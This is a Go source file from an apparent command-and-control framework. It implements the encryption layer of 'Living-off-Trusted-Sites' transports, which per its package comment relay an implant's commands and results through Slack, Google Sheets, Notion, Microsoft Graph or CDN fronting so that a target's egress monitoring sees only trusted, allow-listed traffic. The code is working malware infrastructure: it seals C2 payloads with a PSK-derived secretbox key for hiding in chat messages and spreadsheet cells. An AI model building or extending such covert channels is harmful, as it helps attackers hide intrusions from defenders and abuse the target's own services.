// Package lots implements Living-off-Trusted-Sites C2 transports (blueprint
// Module E). Instead of talking to operator-owned infrastructure, an agent
// relays its command/result traffic through a high-reputation SaaS the target
// already uses — Slack, Google Sheets, Notion, Microsoft Graph — or fronts it
// through a CDN edge (IOC-R6). Egress monitoring sees ordinary API calls to a
// trusted, allow-listed destination.
//
// Every payload placed on a trusted site is sealed with NaCl secretbox under a
// key derived from the mesh PSK, so publishing to a shared channel never
// reveals plaintext to the SaaS operator (or anyone else without the PSK) and
// secretbox authenticity means only PSK holders can forge a valid message. This
// is the same envelope pattern used by the dead-drop cascade (pkg/discovery) and
// the polling fallback (pkg/polling), with a distinct key domain so a leaked
// LoTS key cannot decrypt drops or poll traffic.
package lots

import (
	"crypto/rand"
	"encoding/base64"
	"fmt"

	"golang.org/x/crypto/nacl/secretbox"

	"internal/sync-mesh/pkg/keyderiv"
)

const (
	nonceSize = 24
	keySize   = 32
)

// Sealer seals and opens LoTS messages with a PSK-derived key.
type Sealer struct {
	key [keySize]byte
}

// NewSealer derives the channel key from the PSK. The "lots:" domain separator
// keeps this key distinct from the dead-drop and polling keys derived from the
// same PSK.
func NewSealer(psk string) *Sealer {
	return &Sealer{key: keyderiv.Key32(psk, "lots")}
}

// Seal encrypts plaintext and returns a base64 token safe to embed in text-based
// SaaS content (a chat message, a spreadsheet cell, a Notion paragraph).
func (s *Sealer) Seal(plaintext []byte) (string, error) {
	var nonce [nonceSize]byte
	if _, err := rand.Read(nonce[:]); err != nil {
		return "", err
	}
	out := make([]byte, nonceSize, nonceSize+len(plaintext)+secretbox.Overhead)
	copy(out, nonce[:])
	sealed := secretbox.Seal(out, plaintext, &nonce, &s.key)
	return base64.StdEncoding.EncodeToString(sealed), nil
}

// Open reverses Seal. It returns an error for tokens that are not valid base64,
// are too short, or fail authentication (wrong PSK / foreign content).
func (s *Sealer) Open(token string) ([]byte, error) {
	data, err := base64.StdEncoding.DecodeString(token)
	if err != nil {
		return nil, fmt.Errorf("lots: bad base64: %w", err)
	}
	if len(data) < nonceSize+secretbox.Overhead {
		return nil, fmt.Errorf("lots: message too short")
	}
	var nonce [nonceSize]byte
	copy(nonce[:], data[:nonceSize])
	plain, ok := secretbox.Open(nil, data[nonceSize:], &nonce, &s.key)
	if !ok {
		return nil, fmt.Errorf("lots: decryption failed (wrong PSK?)")
	}
	return plain, nil
}
